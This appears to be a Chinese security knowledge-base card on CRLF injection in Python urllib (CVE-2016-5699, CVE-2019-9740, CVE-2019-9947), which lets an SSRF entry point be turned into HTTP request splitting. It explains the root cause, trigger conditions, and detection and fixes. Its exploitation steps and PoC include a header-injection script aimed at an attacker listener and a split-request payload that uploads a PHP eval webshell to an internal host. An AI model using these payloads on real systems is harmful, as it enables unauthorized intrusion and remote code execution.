---
id: web-generic-crlf-python-urllib-status-line-request-splitting-ssrf
title: Python urllib/urllib2 URL 换行未过滤（CVE-2016-5699/CVE-2019-9740/CVE-2019-9947）：在请求行注入头或完整 HTTP 请求用于 SSRF
type: scenario
domain: web
path: web/generic/crlf
technique: python-urllib-crlf-request-line-injection-ssrf
aliases:
- Python urllib CRLF 注入
- CVE-2016-5699
- CVE-2019-9740
- CVE-2019-9947
- urllib 请求拆分
- urlopen CRLF
tags:
- python
- urllib
- crlf
- http-request-splitting
- ssrf
- cve-2016-5699
- cve-2019-9740
- cve-2019-9947
cve:
- CVE-2016-5699
- CVE-2019-9740
- CVE-2019-9947
severity: high
confidence: high
status: verified
affected_versions: Python 2.x ≤ 2.7.16（urllib2）、Python 3.x ≤ 3.7.2（urllib）（原文标注）
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V740
  verified_at: '2026-11-14T07:50:59+08:00'
  notes: 已对照原文与截图逐项核对：受影响版本按原文显式标记（Python 2.x≤2.7.16 的 urllib2、Python 3.x≤3.7.2 的 urllib）；CVE-2016-5699/2019-9740/2019-9947 与原文一致；头注入 PoC 与图10 抓包（Set-Cookie 注入、尾部残留 HTTP/1.1）、完整 POST 请求拆分结构与图11 抓包一致；与 CFITSIO EFS、SoapClient、Node latin1 卡的 dedup 边界成立。未验证点：未复跑 PoC；原文 bUUOJ 上传 pug 模板读 flag 的真题链未逐字写入卡内（利用步骤已覆盖同等流程）。
---

## 一句话结论

受影响版本的 Python `urllib.request.urlopen()` / `urllib2.urlopen()` 在把用户可控 URL 拼成请求行时不过滤 CR/LF（CVE-2016-5699、CVE-2019-9740、CVE-2019-9947），攻击者在 URL 的 path/query 中插入 `\r\n` 并用一个假 `HTTP/1.1` 闭合原请求行，即可在状态行后注入任意请求头；插入两个 CRLF 并再构造一次请求闭合原请求尾部，即可把一次 SSRF 变成对目标内网的任意完整 HTTP 请求（如 multipart 文件上传）。

## 原理

- **请求行的构造方式**：urllib 把 `GET <path> HTTP/1.1` 和各请求头按 `\r\n` 拼接后写入 socket。漏洞版本对 URL 中的 `%0d%0a` 或原始 CR/LF 不做拒绝，CRLF 被原样写进请求行，服务端按行解析时就把后面的内容当作新的一行。
- **注入请求头**：构造 `http://host/?a=1 HTTP/1.1\r\nCRLF-injection: True\r\nSet-Cookie: ...`。`?a=1` 后紧跟的 ` HTTP/1.1` 把原本的请求行补完整，第一个 CRLF 结束请求行，后续内容成为合法首部；原本 urllib 自动追加的 `HTTP/1.1` 则留在注入头的值末尾，不影响。
- **注入完整请求（请求拆分）**：在 URL 中放入 `?a=1 HTTP/1.1\r\n\r\n<完整 POST 请求>\r\n\r\nGET / HTTP/1.1\r\nx:`。两个 CRLF 结束原请求的头部，随后是攻击者构造的第二个请求；由于 urllib 仍会在 URL 末尾追加自己的 ` HTTP/1.1`，最后再用一个 `GET / HTTP/1.1` 和 `x:` 把它闭合，形成三个结构完整的请求。内网服务会把注入的 POST 当作独立请求处理，从而完成“SSRF 打内网受限接口/上传文件”。
- **为什么成立**：漏洞根因是 URL 解析与 HTTP 报文序列化之间的信任边界错误——urlopen 假定 URL 中不存在控制字符，未在写入前做 percent-encode 或校验；而 HTTP/1.1 的语法又以 CRLF 作为行分隔符，控制字符进入序列化结果即可改变报文结构。
- **适用前提**：目标是「把用户可控 URL 交给 urllib 发起请求」的 SSRF 入口；Python 版本落在受影响区间。CVE-2016-5699 为初报，CVE-2019-9740/9947 为后续未修复完全的变体（query/path 等位置）。

## 触发条件

- Python 2.x ≤ 2.7.16（urllib2）或 Python 3.x ≤ 3.7.2（urllib）（原文标注）。
- 应用把用户输入直接拼接为 urlopen 的 URL（典型 SSRF），且未对 CR/LF 做过滤或重新编码。
- 攻击者能控制 URL 的 path/query 部分（URL 编码的 `%0d%0a` 或原始换行，取决于入口解码）。
- 内网目标接受 HTTP 请求且存在可被二次请求利用的接口（上传、内部管理接口等）。

## 利用步骤

1. 确认 SSRF 入口会把参数拼进 urlopen 的 URL，并确认 Python 版本受影响。
2. 先用 `?a=1 HTTP/1.1\r\nCRLF-injection: True\r\nSet-Cookie: PHPSESSID=whoami` 验证请求头注入（在可控 VPS 上监听确认）。
3. 构造完整上传 POST 请求（multipart，包含文件名与内容），在 URL 中依次放：` HTTP/1.1\r\n\r\n` + POST 请求 + `\r\n\r\nGET / HTTP/1.1\r\ntest:`。
4. 对 URL 做一次/多次 URL 编码以通过入口校验，触发内网 POST 上传，再访问上传结果。

## PoC

```python
import urllib.request, urllib.error

# 头注入验证
url = "http://attacker:4000?a=1 HTTP/1.1\r\nCRLF-injection: True\r\nSet-Cookie: PHPSESSID=whoami"
try:
    print(urllib.request.urlopen(url).info())
except urllib.error.URLError as e:
    print(e)
```

```text
# 请求拆分注入完整 POST（摘自原文的结构，payload 需按入口编码）
GET /?a=1 HTTP/1.1\r\n\r\n
POST /upload.php HTTP/1.1\r\n
Host: 127.0.0.1\r\n
Content-Type: multipart/form-data; boundary=----boundary\r\n
Content-Length: <len>\r\n
\r\n
------boundary\r\n
Content-Disposition: form-data; name="uploaded"; filename="shell.php"\r\n
Content-Type: application/octet-stream\r\n
\r\n
<?php eval($_POST["whoami"]);?>\r\n
------boundary--\r\n
\r\n
GET / HTTP/1.1\r\n
test:
```

## 变体与关联

- 同源 SSRF 请求拆分：PHP `SoapClient` 的 `user_agent` 选项可直接含 `\r\n`，注入头或 POST body 见 [[web-php-native-class-soapclient-call-ssrf-crlf]]；Node.js 低版本另可用 Unicode latin1 截断绕过 CRLF 过滤，见 [[web-generic-crlf-nodejs-unicode-latin1-truncation-request-splitting]]。
- 客户端侧 CRLF 的其他载体：PHP `fsockopen` 把用户输入的 host 拼进 `Host:` 头同样可注入，但若 host 本身可控则无额外危害，需结合目的地限制才有意义。
- 服务端响应侧 CRLF（Location/Set-Cookie）见 [[web-generic-crlf-nginx-uri-location-set-cookie]]。

## 检测与防御

- 检测：应用请求日志中出现 URL 内含 `%0d%0a`/`\r\n`、请求行尾出现重复的 `HTTP/1.1`、单次 SSRF 触发对内网多个路径/方法的请求。
- 修复：升级 Python 至修复版本；对进入 urlopen 的 URL 做严格解析与重建（scheme/host/port/path 白名单 + 重新 percent-encode），拒绝任何控制字符；SSRF 出站做目的地白名单与协议限制。
- 加固：不要把用户输入直接拼进 HTTP 客户端；对 URL 做 `urlsplit` 后逐段校验，再交给 requests/urllib 重新序列化。
